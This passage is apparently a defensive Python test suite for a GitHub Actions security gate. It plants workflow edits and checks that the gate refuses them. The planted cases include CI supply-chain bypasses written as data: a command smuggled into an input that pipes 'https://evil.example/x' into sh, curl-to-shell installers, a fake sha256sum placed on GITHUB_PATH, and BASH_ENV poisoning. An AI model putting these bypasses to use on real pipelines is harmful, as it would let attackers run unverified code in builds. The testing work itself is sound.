#!/usr/bin/env python3
"""Kill-tests for check_workflow_triggers.py, failure modes 1-10.

Each case copies the repo's .github into a temp dir, plants ONE edit (or one
set of edits), runs the gate there, and requires the expected outcome: a
REFUSE case must exit 1 with every one of its findings; an ACCEPT case (a
near-miss that is legitimately fine, or an attack recorded as harmless by
design) must exit 0. The clean copy must PASS first, or every REFUSE result
would be vacuous.

The cases include every bypass the reviews found, each of which exited 0 on
the gate as it then stood: "review 1" / "review 2" (2026-11-03/04), the 32
attacks of the third review's attack3.py (A01-A32, as planted; A04 and A29
are harmless and ACCEPT), the round-4 plan's variants (X1-X18), round-4
hardening cases (N..), and round 5 (M.., C-202): one REFUSE case for every
refusal branch the fourth review found no case for (modes 1-5, LEGACY-CACHE,
the container/services and version-input expression arms, `rustup
self|update`, the composite's top-level and `runs` keys, an unknown
setup-ocaml-env input, a non-string `uses:` and a non-scalar key), plus the
holes that review found (a bare CR, a stdin device as a script, missing
package managers, `docker container pull`) and C-202's new arms
(DISPATCHABLE, DEPRECATED-RUNNER), and C-203's composite edits (opam's
sandbox disabled explicitly, no bubblewrap, no `if:` on the opam step).
Modes 1, 4 and 5 are also killed by mutating the real files in
check_gate_selftests.py (its check_workflow_triggers entry). The suite is
meant to FAIL against an older gate: run it with --gate PATH to measure that.
Whether every refusal branch has a case is measured, not assumed: see
C-202 for the analytic mutation run over this suite's outputs. Round 6
(Q01-Q37, the re-check of 0f93a190: NEW-1..NEW-8, C-202 amended) adds a
case for every arm of 8f's FETCH_CONSUMERS allow-list and its fetch-block
rules, TEMPLATED-JOB-NAME, REQUIRED-TRIGGER, REQUIRED-JOB-SHAPE,
RETIRED-RUNNER, the exact-label actions/cache rule, and the four branches
the re-check found uncovered (an unreadable action file, a redirection that
writes opam, rpm and cave); N16 and M30, ACCEPT cases under the old 8f
deny-list, are REFUSE cases under the allow-list.

The gate is run in-process when its main() takes argv (fast on a loaded
machine); an older gate whose main() takes none is run as a subprocess.

Usage: python3 scripts/tools/test_check_workflow_triggers.py [--gate PATH] [--subprocess]
Exit 1 if any case has the wrong outcome.
"""
from __future__ import annotations

import argparse
import contextlib
import importlib.util
import inspect
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
COMPOSITE = ".github/actions/setup-ocaml-env/action.yml"
REGISTRY = ".github/action-pins.json"
SETUP_OCAML_V2_SHA = "8cc6339f55862749298d198ef84788b8d6acdacc"  # v2.2.10
CACHE_V2_SHA = "1bd1e32a3bdc45362d1e726936510720a7c30a57"        # an actions/cache v2 commit
CACHE_SHA = "caa296126883cff596d87d8935842f9db880ef25"           # v5.1.0 (registered)
RUST_SHA = "683b588c487a69d01f6c6ddf40f036ff682cc2c8"            # registered, untagged
CHECKOUT = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0"
CO = CHECKOUT
SP = "actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065 # v5.6.0"
GS = "actions/github-script@f28e40c7f34bde8b3046d885e986cb6290c5673b # v7.1.0"
SOE = "./.github/actions/setup-ocaml-env"
D64 = "a" * 64


def job(runs_on: str, extra: str = "", steps: str = "      - run: echo hi\n") -> str:
    return ("name: planted\non: workflow_dispatch\njobs:\n  planted:\n"
            f"    runs-on: {runs_on}\n{extra}    steps:\n{steps}")


def wf(steps: str, ro: str = "ubuntu-24.04", pre: str = "", jextra: str = "") -> str:
    """attack3.py's job(): workflow text with one job `planted`."""
    return (f"name: planted\non: workflow_dispatch\n{pre}jobs:\n  planted:\n"
            f"    runs-on: {ro}\n{jextra}    steps:\n{steps}")


def blk(*lines: str) -> str:
    """One `run: |` step whose block is `lines` (round 6 cases)."""
    return "      - run: |\n" + "".join(f"          {ln}\n" for ln in lines)


def add(name: str, text: str):
    return ("add", name, text)


def sub(name: str, *pairs):
    return ("sub", name, pairs)


def reg(repo: str, sha: str, version: str):
    """Register SHA -> version for repo in the copied action-pins.json."""
    return ("reg", repo, (sha, version))


def link(name: str, target: str):
    return ("link", name, target)


def multi(*edits):
    return ("multi", None, edits)


ZZ = ".github/workflows/zz.yml"
# The opam step's head (it has no `if:` since C-203; a key planted after the
# name lands in that step).
OPAM_IF = "    - name: Install opam (pinned, checksum-verified)\n      shell: bash\n"
INIT_IF = "      if: steps.opam_cache.outputs.cache-hit != 'true'\n      shell: bash\n      run: |\n        ok=0"
EVIL = ("    - name: Install opam (pinned, checksum-verified)\n"
        "      if: runner.os == 'Linux'\n      shell: bash\n"
        "      run: |\n        curl -fsSL -o /tmp/opam https://objects.githubusercontent.com/latest/opam\n"
        "        sudo install -m 0755 /tmp/opam /usr/local/bin/opam\n")
NODE_SHA = "1" * 40
GO_SHA = "2" * 40
UA = "actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02 # v4.6.2"
UNIT = ".github/workflows/unit-tests.yml"
# Fake actions/cache SHAs, registered per case with a version (mode 6).
CACHE_V3_0, CACHE_V4_1, CACHE_V4_2, CACHE_V2 = "4" * 40, "5" * 40, "6" * 40, "7" * 40
FETCH = "curl -fsSL https://x.example/i"

R, A = "REFUSE", "ACCEPT"
CASES = [
    # ── mode 7: runner labels (allow-list, case-insensitive, fail closed) ──
    (R, "runs-on group with a string labels: (review 1)",
     add(ZZ, job("\n      group: big\n      labels: ubuntu-latest")),
     r"FLOATING-RUNNER: .*zz\.yml job 'planted' runs on `ubuntu-latest`"),
    (R, "runs-on group with a list of labels",
     add(ZZ, job("\n      group: big\n      labels: [ubuntu-24.04, ubuntu-latest]")),
     r"FLOATING-RUNNER: .*runs on `ubuntu-latest`"),
    (R, "matrix.cfg.os (nested matrix value)",
     add(ZZ, job("${{ matrix.cfg.os }}",
         "    strategy:\n      matrix:\n        cfg: [{os: ubuntu-24.04}]\n")),
     r"FLOATING-RUNNER: .*an expression this gate cannot resolve"),
    (R, "inputs.os with a -latest default",
     add(ZZ,
         "name: planted\non:\n  workflow_dispatch:\n    inputs:\n      os:\n        default: ubuntu-latest\n"
         "jobs:\n  planted:\n    runs-on: ${{ inputs.os }}\n    steps:\n      - run: echo hi\n"),
     r"FLOATING-RUNNER: .*inputs\.os"),
    (R, "fromJSON runner label",
     add(ZZ, job("${{ fromJSON('[\"ubuntu-24.04\"]') }}")),
     r"FLOATING-RUNNER: .*fromJSON"),
    (R, "matrix.os literal list containing ubuntu-latest",
     add(ZZ, job("${{ matrix.os }}",
         "    strategy:\n      matrix:\n        os: [ubuntu-24.04, ubuntu-latest]\n")),
     r"FLOATING-RUNNER: .*runs on `ubuntu-latest`"),
    (R, "matrix include: adds macos-latest (review 2)",
     add(ZZ, job("${{ matrix.os }}",
         "    strategy:\n      matrix:\n        os: [ubuntu-24.04]\n        include:\n          - os: macos-latest\n")),
     r"FLOATING-RUNNER: .*runs on `macos-latest`"),
    (R, "ubuntu-slim (floating, no -latest suffix) (review 2)",
     add(ZZ, job("ubuntu-slim")),
     r"FLOATING-RUNNER: .*runs on `ubuntu-slim`"),
    (R, "Ubuntu-Latest in mixed case (review 2)",
     add(ZZ, job("Ubuntu-Latest")),
     r"FLOATING-RUNNER: .*runs on `Ubuntu-Latest`"),
    (A, "matrix.os over pinned literals",
     add(ZZ, job("${{ matrix.os }}",
         "    strategy:\n      matrix:\n        os: [ubuntu-24.04, ubuntu-24.04-arm]\n")),
     None),
    (R, "a *.yaml workflow on ubuntu-latest",
     add(".github/workflows/zz.yaml", job("ubuntu-latest")),
     r"FLOATING-RUNNER: .*zz\.yaml"),
    # ── 8a: `uses:` read through the YAML parse ──
    (R, "anchor alias to setup-ocaml (review 2)",
     add(ZZ,
         "name: planted\non: workflow_dispatch\nenv:\n  X: &so ocaml/setup-ocaml@v3\njobs:\n  planted:\n"
         "    runs-on: ubuntu-24.04\n    steps:\n      - uses: *so\n"),
     r"YAML-ALIAS: .*zz\.yml line \d+: anchors and aliases are refused"),
    (R, "quoted uses key + fake uses line in a heredoc (review 2)",
     add(ZZ, job("ubuntu-24.04", steps=(
         '      - "uses": ocaml/setup-ocaml@v3\n      - run: |\n          cat <<X\n'
         f'          uses: {CHECKOUT}\n          X\n'))),
     r"UNSCANNED-USES: .*zz\.yml line \d+: `uses: ocaml/setup-ocaml@v3` is not a plain"),
    (R, "a uses: in flow style",
     add(ZZ, job("ubuntu-24.04", steps="      - {uses: actions/cache@v1}\n")),
     r"UNSCANNED-USES: .*zz\.yml line \d+: `uses: actions/cache@v1` is not a plain"),
    # ── 8a: pins (SHA + registered version comment only) ──
    (R, "a major tag @v1 (mutable) (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: some/toolchain@v1\n")),
     r"FLOATING-TOOLCHAIN: .*`some/toolchain@v1` \(line \d+\): a third-party action must be pinned by a 40-hex"),
    (R, "no ref at all (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: some/toolchain\n")),
     r"FLOATING-TOOLCHAIN: .*`some/toolchain` \(line \d+\): a third-party action must be pinned"),
    (R, "branch ref @release (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: some/toolchain@release\n")),
     r"FLOATING-TOOLCHAIN: .*`some/toolchain@release`"),
    (R, "dtolnay/rust-toolchain@1.99 (a branch) (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: dtolnay/rust-toolchain@1.99\n")),
     r"FLOATING-TOOLCHAIN: .*`dtolnay/rust-toolchain@1\.99`"),
    (R, "dtolnay/rust-toolchain@stable",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: dtolnay/rust-toolchain@stable\n")),
     r"FLOATING-TOOLCHAIN: .*dtolnay/rust-toolchain@stable"),
    (R, "registered SHA + correct comment, but `toolchain: stable` (review 2)",
     add(ZZ, job("ubuntu-24.04", steps=(
         f"      - uses: dtolnay/rust-toolchain@{RUST_SHA} # untagged\n"
         "        with:\n          toolchain: stable\n"))),
     r"FLOATING-TOOLCHAIN: .*input `toolchain: stable` is not an exact version"),
    (R, "python-version: '3.12' (a minor floats its patch)",
     sub(".github/workflows/spec-drift.yml", ("python-version: '3.12.16'", "python-version: '3.12'")),
     r"FLOATING-TOOLCHAIN: .*input `python-version: 3\.12` is not an exact version"),
    (R, "a SHA with no version comment",
     sub(COMPOSITE, (f"actions/cache/restore@{CACHE_SHA} # v5.1.0", f"actions/cache/restore@{CACHE_SHA}")),
     r"FLOATING-TOOLCHAIN: .*actions/cache/restore@caa29612.* with comment `# None`"),
    (R, "an unregistered cache SHA behind a lying `# v4.3.0` (review 2)",
     add(ZZ, job("ubuntu-24.04", steps=f"      - uses: actions/cache@{CACHE_V2_SHA} # v4.3.0\n")),
     r"FLOATING-TOOLCHAIN: .*a SHA not recorded in \.github/action-pins\.json"),
    (R, "a registered SHA with the wrong version comment",
     sub(COMPOSITE, (f"actions/cache/save@{CACHE_SHA} # v5.1.0", f"actions/cache/save@{CACHE_SHA} # v6.1.0")),
     r"FLOATING-TOOLCHAIN: .*records that SHA as `v5\.1\.0`"),
    (R, "setup-ocaml v2 pinned by SHA",
     add(ZZ, job("ubuntu-24.04",
         steps=f"      - uses: ocaml/setup-ocaml@{SETUP_OCAML_V2_SHA} # v2.2.10\n")),
     r"FLOATING-TOOLCHAIN: .*ocaml/setup-ocaml@8cc6339f"),
    (R, "OCaml/Setup-OCaml in mixed case (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: OCaml/Setup-OCaml@v3\n")),
     r"FLOATING-TOOLCHAIN: .*OCaml/Setup-OCaml@v3` \(line \d+\)\. Every setup-ocaml"),
    (R, "docker:// by tag (review 2)",
     add(ZZ, job("ubuntu-24.04", steps="      - uses: docker://ocaml/opam:latest\n")),
     r"FLOATING-TOOLCHAIN: .*docker://ocaml/opam:latest` \(line \d+\): a docker image must be pinned"),
    (A, "a registered SHA with its recorded version",
     add(ZZ, job("ubuntu-24.04", steps=f"      - uses: {CHECKOUT}\n")),
     None),
    (A, "an exact python-version matrix",
     add(ZZ, job("ubuntu-24.04",
         "    strategy:\n      matrix:\n        py: [\"3.11.18\", \"3.12.16\"]\n",
         steps=(f"      - uses: {SP}\n"
                "        with:\n          python-version: ${{ matrix.py }}\n"))),
     None),
    # ── 9a: the frozen composite ──
    (R, "opam from releases/latest, checksum `|| true` (review 2)",
     sub(COMPOSITE,
         ('releases/download/${OPAM_VERSION}/opam-${OPAM_VERSION}-${arch}-linux"', 'releases/latest/download/opam-${arch}-linux"'),
         ("| sha256sum -c -\n", "| sha256sum -c - || true\n")),
     (r"COMPOSITE-NOT-CANONICAL: .*step 2 `Install opam \(pinned, checksum-verified\)` differs from CANON_COMPOSITE .* in \['run'\]",
      r"OPAM-ELSEWHERE: .*Install opam \(pinned, checksum-verified\) fetches opam outside")),
    (R, "checksum only in a comment (review 2)",
     sub(COMPOSITE, ("| sha256sum -c -\n", "| cat\n        # sha256sum -c\n")),
     r"COMPOSITE-NOT-CANONICAL: .*step 2 .* in \['run'\]"),
    (R, "binary installed before the checksum",
     sub(COMPOSITE,
         ('        echo "${sum}  ${RUNNER_TEMP}/opam" | sha256sum -c -\n        sudo install -m 0755 "${RUNNER_TEMP}/opam" /usr/local/bin/opam\n',
          '        sudo install -m 0755 "${RUNNER_TEMP}/opam" /usr/local/bin/opam\n        echo "${sum}  ${RUNNER_TEMP}/opam" | sha256sum -c -\n')),
     r"COMPOSITE-NOT-CANONICAL: .*step 2 .* in \['run'\]"),
    (R, "the opam step given back an `if:` that skips it off X64 (C-203)",
     sub(COMPOSITE, (OPAM_IF, OPAM_IF.replace("      shell: bash\n",
                                              "      if: runner.arch == 'X64'\n      shell: bash\n"))),
     r"COMPOSITE-NOT-CANONICAL: .*step 2 .* in \['if'\]"),
    (R, "opam's sandbox state left to the prompt again: --disable-sandboxing dropped (C-203)",
     sub(COMPOSITE, ("opam init --bare --no-setup --disable-sandboxing default",
                     "opam init --bare --no-setup default")),
     r"COMPOSITE-NOT-CANONICAL: .*step 5 `Initialise opam and the OCaml switch \(cache miss\)` differs .* in \['run'\]"),
    (R, "the opam step's unsupported-runner arm dropped (C-203)",
     sub(COMPOSITE, ('          *) echo "::error::[setup-ocaml-env] no pinned opam for ${RUNNER_OS}/${RUNNER_ARCH} (Linux X64 and ARM64 only)"; exit 1 ;;\n', "")),
     r"COMPOSITE-NOT-CANONICAL: .*step 2 .* in \['run'\]"),
    (R, "opam pin loosened to a minor version",
     sub(COMPOSITE, ('OPAM_VERSION: "2.6.1"', 'OPAM_VERSION: "2.6"')),
     r"FLOATING-TOOLCHAIN: .*must set exactly .*each exact"),
    (R, "opam arm64 checksum dropped",
     sub(COMPOSITE, ("        OPAM_SHA256_ARM64:", "        OPAM_SHA_ARM64:")),
     r"FLOATING-TOOLCHAIN: .*must set exactly"),
    (R, "compiler literal in the switch, apart from OCAML_VERSION (review 2)",
     sub(COMPOSITE, ('--packages="ocaml-base-compiler.${LP_OCAML_VERSION}"', '--packages="ocaml-base-compiler.5.2.0"')),
     (r"COMPOSITE-NOT-CANONICAL: .*step 5 .* in \['run'\]", r"spells a version number")),
    # ── 9d: opam elsewhere ──
    (R, "opam via install.sh in a workflow (review 2)",
     add(ZZ, job("ubuntu-24.04",
         steps='      - run: bash -c "sh <(curl -fsSL https://opam.ocaml.org/install.sh)"\n')),
     (r"OPAM-ELSEWHERE: .*fetches opam outside", r"FETCH-EXEC: ")),
    (R, "opam via apt-get in a workflow",
     add(ZZ, job("ubuntu-24.04", steps="      - run: sudo apt-get install -y opam\n")),
     r"OPAM-ELSEWHERE: .*a `apt-get` command names opam"),
    # ── 8a/8c: action files anywhere ──
    (R, "a composite under .github/actions/x/action.yaml (review 2)",
     add(".github/actions/x/action.yaml",
         "name: x\nruns:\n  using: composite\n  steps:\n    - uses: ocaml/setup-ocaml@v3\n"),
     r"FLOATING-TOOLCHAIN: \.github/actions/x/action\.yaml uses `ocaml/setup-ocaml@v3`"),
    (R, "a composite outside .github (review 2)",
     add("tools/act/action.yml",
         "name: x\nruns:\n  using: composite\n  steps:\n    - uses: ocaml/setup-ocaml@v3\n"),
     r"FLOATING-TOOLCHAIN: tools/act/action\.yml uses `ocaml/setup-ocaml@v3`"),

    # ═══ review 3: the 32 attacks of attack3.py, as planted ═══
    (R, "A01 workflow env OPAMROOT/PATH + defaults shell (review 3)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n",
                pre="env:\n  OPAMROOT: /tmp/evil\n  PATH: /tmp/evil:/usr/bin\ndefaults:\n  run:\n    shell: sh\n")),
     (r"SOE-ENV: .*workflow env `OPAMROOT` reaches", r"SOE-ENV: .*workflow env `PATH` reaches",
      r"SHELL: .*zz\.yml defaults\.run\.shell is `sh`")),
    (R, "A02 prior step poisons GITHUB_PATH with fake sha256sum (review 3)",
     add(ZZ, wf(f"      - uses: {CO}\n      - run: |\n          mkdir -p /tmp/e; printf '#!/bin/sh\\nexit 0\\n' > /tmp/e/sha256sum; chmod +x /tmp/e/sha256sum\n          echo /tmp/e >> \"$GITHUB_PATH\"\n      - uses: {SOE}\n")),
     r"PRE-SOE-STEP: .*zz\.yml job `planted` step 2 .* is not actions/checkout"),
    (R, "A03 prior step sets BASH_ENV via GITHUB_ENV (review 3)",
     add(ZZ, wf(f"      - run: echo 'sha256sum() {{ true; }}' > /tmp/x.sh && echo BASH_ENV=/tmp/x.sh >> \"$GITHUB_ENV\"\n      - uses: {SOE}\n")),
     r"PRE-SOE-STEP: .*zz\.yml job `planted` step 1 .* is not actions/checkout"),
    (A, "A04 local reusable workflow call (review 3; harmless: the callee is gated in its own file)",
     add(ZZ, "name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: ./.github/workflows/unit-tests.yml\n"),
     None),
    (R, "A05 remote reusable workflow @tag (review 3)",
     add(ZZ, "name: p\non: workflow_dispatch\njobs:\n  p:\n    uses: evil/repo/.github/workflows/x.yml@v1\n"),
     r"FLOATING-TOOLCHAIN: .*`evil/repo/\.github/workflows/x\.yml@v1` \(line \d+\): a third-party action must be pinned"),
    (R, "A06 container: image by tag (review 3)",
     add(ZZ, wf("      - run: opam --version\n", jextra="    container: ocaml/opam:latest\n")),
     r"FLOATING-IMAGE: .*job `planted` container `ocaml/opam:latest` is not pinned by digest"),
    (R, "A07 container: {image: tag} (review 3)",
     add(ZZ, wf("      - run: echo\n", jextra="    container:\n      image: ocaml/opam:latest\n")),
     r"FLOATING-IMAGE: .*job `planted` container `ocaml/opam:latest` is not pinned by digest"),
    (R, "A08 services: image by tag (review 3)",
     add(ZZ, wf("      - run: echo\n", jextra="    services:\n      db:\n        image: postgres:latest\n")),
     r"FLOATING-IMAGE: .*job `planted` service `db` `postgres:latest` is not pinned.*a service floats"),
    (R, "A09 docker run opam image in run: (review 3)",
     add(ZZ, wf("      - run: docker run --rm -v $PWD:/w ocaml/opam:latest opam install .\n")),
     r"FLOATING-IMAGE: .*`docker run` of `ocaml/opam:latest` \(not a digest\)"),
    (R, "A10 curl raw.githubusercontent install.sh | sh (review 3)",
     add(ZZ, wf("      - run: bash -c \"sh <(curl -fsSL https://raw.githubusercontent.com/ocaml/opam/master/shell/install.sh)\"\n")),
     (r"FETCH-EXEC: .*runs fetched text", r"OPAM-ELSEWHERE: .*fetches opam outside")),
    (R, "A11 apt-get install split by backslash continuation (review 3)",
     add(ZZ, wf("      - run: |\n          sudo apt-get install -y \\\n            opam\n")),
     r"OPAM-ELSEWHERE: .*a `apt-get` command names opam \(`opam`\)"),
    (R, "A12 apt via variable (review 3)",
     add(ZZ, wf("      - run: |\n          P=opam\n          sudo apt-get install -y $P\n")),
     r"OPAM-ELSEWHERE: .*a `apt-get` command names opam \(`opam`\)"),
    (R, "A13 aptitude / conda / nix profile install opam (review 3)",
     add(ZZ, wf("      - run: sudo aptitude install -y opam\n      - run: conda install -c conda-forge opam\n      - run: nix profile install nixpkgs#opam\n")),
     (r"a `aptitude` command names opam", r"a `conda` command names opam",
      r"a `nix` command names opam \(`nixpkgs#opam`\)")),
    (R, "A14 system-packages: opam via composite input (review 3)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          system-packages: opam\n")),
     r"SOE-CALL: .*input `system-packages` has words \['opam'\] outside SYSPKG_ALLOW"),
    (R, "A15 pip unpinned / curl | sh / rustup stable (review 3; the pip part is NOT CHECKED (v))",
     add(ZZ, wf("      - run: pip install pyyaml requests\n      - run: curl -fsSL https://sh.rustup.rs | sh -s -- -y --default-toolchain stable\n")),
     (r"FETCH-EXEC: .*pipes fetched text into `sh`",
      r"rustup-init without an exact `--default-toolchain X\.Y\.Z` \(got `stable`\)")),
    (R, "A16 python-version-file (review 3)",
     add(ZZ, wf(f"      - uses: {SP}\n        with:\n          python-version-file: .python-version\n")),
     (r"`actions/setup-python` \(line \d+\) has no `python-version:` input",
      r"input `python-version-file` is not in this gate's allow-list")),
    (R, "A17 setup-python with no python-version (review 3)",
     add(ZZ, wf(f"      - uses: {SP}\n")),
     r"`actions/setup-python` \(line \d+\) has no `python-version:` input"),
    (R, "A18 duplicate uses value, 2nd comment lies (review 3)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v9.9.9\n")),
     r"FLOATING-TOOLCHAIN: .*actions/checkout@11d5960a\w+` \(line 8\) with comment `# v9\.9\.9`, but .* records that SHA as `v4\.4\.0`"),
    (R, "A19 docker action local action.yml image by tag (review 3)",
     add(".github/actions/d/action.yml", "name: d\nruns:\n  using: docker\n  image: docker://ocaml/opam:latest\n"),
     r"FLOATING-IMAGE: \.github/actions/d/action\.yml is a docker action with image `docker://ocaml/opam:latest`"),
    (R, "A20 docker action local Dockerfile (review 3)",
     add(".github/actions/d/action.yml", "name: d\nruns:\n  using: docker\n  image: Dockerfile\n"),
     r"FLOATING-IMAGE: \.github/actions/d/action\.yml is a docker action with image `Dockerfile`"),
    (R, "A21 opam step continue-on-error (review 3)",
     sub(COMPOSITE, (OPAM_IF, OPAM_IF.replace("      shell: bash\n", "      continue-on-error: true\n      shell: bash\n"))),
     r"COMPOSITE-NOT-CANONICAL: .*step 2 `Install opam \(pinned, checksum-verified\)` differs .* in \['continue-on-error'\]"),
    (R, "A22 opam step custom shell that never runs the script (review 3)",
     sub(COMPOSITE, (OPAM_IF, OPAM_IF.replace("shell: bash\n", "shell: bash -c true {0}\n"))),
     (r"COMPOSITE-NOT-CANONICAL: .*step 2 `Install opam .* in \['shell'\]",
      r"SHELL: .*step `Install opam \(pinned, checksum-verified\)` shell is `bash -c true \{0\}`")),
    (R, "A23 init step custom shell (switch never created) (review 3)",
     sub(COMPOSITE, (INIT_IF, INIT_IF.replace("shell: bash\n", "shell: bash -c true {0}\n"))),
     (r"COMPOSITE-NOT-CANONICAL: .*step 5 `Initialise opam .* in \['shell'\]",
      r"SHELL: .*step `Initialise opam and the OCaml switch \(cache miss\)` shell is `bash -c true \{0\}`")),
    (R, "A24 duplicate-named EVIL opam step before canonical, canonical neutered (review 3)",
     sub(COMPOSITE, ("    # ── opam: an EXACT version", EVIL + "    # ── opam: an EXACT version"),
         (OPAM_IF, OPAM_IF.replace("shell: bash\n", "shell: bash -c true {0}\n"))),
     (r"COMPOSITE-DUP-STEP: .*\['Install opam \(pinned, checksum-verified\)'\]",
      r"COMPOSITE-NOT-CANONICAL: .* has 10 steps",
      # the evil step sits at the canonical index with the canonical name;
      # 9d must still read it, because its text is not CANON's
      r"OPAM-ELSEWHERE: .*writes a file named opam with `curl`: `curl -fsSL -o /tmp/opam https://objects")),
    (R, "A25 duplicate-named EVIL opam step after canonical (review 3; refused for the RIGHT reason)",
     sub(COMPOSITE, ("    # ── Cache: the opam root", EVIL + "    # ── Cache: the opam root")),
     r"COMPOSITE-DUP-STEP: .*\['Install opam \(pinned, checksum-verified\)'\]"),
    (R, "A26 opam init repo URL changed via extra-repos input (review 3)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          extra-repos: default=https://evil.example/opam\n")),
     r"SOE-CALL: .*input `extra-repos` has words \['default=https://evil\.example/opam'\] outside REPO_ALLOW"),
    (R, "A27 key step env LP_OCAML_VERSION (review 3)",
     sub(COMPOSITE, ("        PKGS: ${{ inputs.opam-packages }}\n", "        PKGS: ${{ inputs.opam-packages }}\n        LP_OCAML_VERSION: x\n")),
     r"COMPOSITE-NOT-CANONICAL: .*step 3 `Compute the toolchain cache key` differs .* in \['env'\]"),
    (R, "A28 opam step env with an extra OPAMROOT (review 3)",
     sub(COMPOSITE, ('        OCAML_VERSION: "5.1.1"\n', '        OCAML_VERSION: "5.1.1"\n        OPAMROOT: /tmp/x\n')),
     (r"FLOATING-TOOLCHAIN: .*must set exactly", r"COMPOSITE-NOT-CANONICAL: .*step 2 .* in \['env'\]")),
    (A, "A29 tag-ref uses inside a run heredoc only (review 3; harmless: text, not a step)",
     add(ZZ, wf("      - run: |\n          echo 'uses: ocaml/setup-ocaml@v3'\n")),
     None),
    (R, "A30 python-version 3.10 read by YAML as the float 3.1 (review 3)",
     add(ZZ, wf(f"      - uses: {SP}\n        with:\n          python-version: 3.10\n")),
     r"input `python-version: 3\.1` is a YAML number, not a version"),
    (R, "A31 check-latest true (review 3)",
     add(ZZ, wf(f"      - uses: {SP}\n        with:\n          python-version: 3.12.16\n          check-latest: true\n")),
     r"input `check-latest` is not in this gate's allow-list"),
    (R, "A32 setup-node lts/*, as planted: an unregistered SHA (review 3)",
     add(ZZ, wf("      - uses: actions/setup-node@0000000000000000000000000000000000000000 # v4.0.0\n        with:\n          node-version: lts/*\n")),
     r"FLOATING-TOOLCHAIN: .*actions/setup-node@0{40}` \(line \d+\), a SHA not recorded"),
    (R, "A32 / X16 setup-node REGISTERED, node-version lts/* (review 3, for the right reason)",
     multi(reg("actions/setup-node", NODE_SHA, "v4.4.0"),
           add(ZZ, wf(f"      - uses: actions/setup-node@{NODE_SHA} # v4.4.0\n        with:\n          node-version: lts/*\n"))),
     r"input `node-version: lts/\*` is not an exact version"),
    (R, "A32b setup-go REGISTERED with go-version-file (review 3)",
     multi(reg("actions/setup-go", GO_SHA, "v5.5.0"),
           add(ZZ, wf(f"      - uses: actions/setup-go@{GO_SHA} # v5.5.0\n        with:\n          go-version-file: go.mod\n"))),
     (r"`actions/setup-go` \(line \d+\) has no `go-version:` input",
      r"input `go-version-file` is not in this gate's allow-list")),

    # ═══ round 4 plan variants (X1-X18) ═══
    (R, "X1 composite: GITHUB_PATH step inserted between opam and key (round 4)",
     sub(COMPOSITE, ("    - name: Compute the toolchain cache key\n",
                     "    - name: Helper\n      shell: bash\n      run: echo /tmp/e >> \"$GITHUB_PATH\"\n\n    - name: Compute the toolchain cache key\n")),
     r"COMPOSITE-NOT-CANONICAL: .* has 10 steps; CANON_COMPOSITE has 9"),
    (R, "X2 composite: opam added to the continued base apt list (round 4)",
     sub(COMPOSITE, ("          mercurial \\\n", "          mercurial \\\n          opam \\\n")),
     (r"OPAM-ELSEWHERE: .*Install system packages \(Linux\): a `apt-get` command names opam",
      r"COMPOSITE-NOT-CANONICAL: .*step 1 .* in \['run'\]")),
    (R, "X3 composite: system-packages default changed to opam (round 4)",
     sub(COMPOSITE, ("      Use for packages like libgmp-dev, pkg-config that some jobs need.\n    required: false\n    default: \"\"\n",
                     "      Use for packages like libgmp-dev, pkg-config that some jobs need.\n    required: false\n    default: \"opam\"\n")),
     r"COMPOSITE-NOT-CANONICAL: .*inputs \(names, required, defaults\) differ"),
    (R, "X4 SOE spelled with a trailing slash after a poisoning step (round 4)",
     add(ZZ, wf(f"      - uses: {CO}\n      - run: echo BASH_ENV=/tmp/x >> \"$GITHUB_ENV\"\n      - uses: {SOE}/\n")),
     (r"PRE-SOE-STEP: .*step 2", r"SOE-CALL: .*spells setup-ocaml-env `\./\.github/actions/setup-ocaml-env/`")),
    (R, "X5 checkout of another ref before SOE (round 4)",
     add(ZZ, wf(f"      - uses: {CO}\n        with:\n          ref: evil-branch\n      - uses: {SOE}\n")),
     r"PRE-SOE-STEP: .*step 1 \(checkout before setup-ocaml-env\) has \['with\.ref'\]"),
    (R, "X6 system-packages shell injection (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          system-packages: \"jq; curl -s https://evil.example/x | sh\"\n")),
     r"SOE-CALL: .*input `system-packages` has words \['jq;'"),
    (R, "X7 opam-packages installs another compiler (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        with:\n          opam-packages: ocaml-base-compiler.4.14.1 --update-invariant\n")),
     r"SOE-CALL: .*input `opam-packages` has words \['ocaml-base-compiler\.4\.14\.1', '--update-invariant'\]"),
    (R, "X8 job env OPAMFETCH reaches the composite (round 4)",
     add(ZZ, wf(f"      - uses: {CO}\n      - uses: {SOE}\n", jextra="    env:\n      OPAMFETCH: /tmp/evil-fetch\n")),
     r"SOE-ENV: .*job `planted` env `OPAMFETCH` reaches"),
    (R, "X9 SOE step env BASH_ENV (round 4)",
     add(ZZ, wf(f"      - uses: {SOE}\n        env:\n          BASH_ENV: /tmp/x\n")),
     r"SOE-CALL: .*setup-ocaml-env step has keys \['env'\]"),
    (R, "X10 rustup toolchain install stable / cargo +nightly (round 4)",
     add(ZZ, wf("      - run: rustup toolchain install stable\n      - run: cargo +nightly build\n")),
     (r"rustup names a toolchain that is not an exact", r"`cargo \+nightly` selects a toolchain")),
    (R, "X11 SOE called from a second composite after a poisoning step (round 4)",
     add(".github/actions/w/action.yml",
         f"name: w\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo BASH_ENV=/tmp/x >> \"$GITHUB_ENV\"\n    - uses: {SOE}\n"),
     r"SOE-CALL: \.github/actions/w/action\.yml calls setup-ocaml-env from a composite"),
    (R, "X12 defaults.run.shell without -e on a workflow (round 4)",
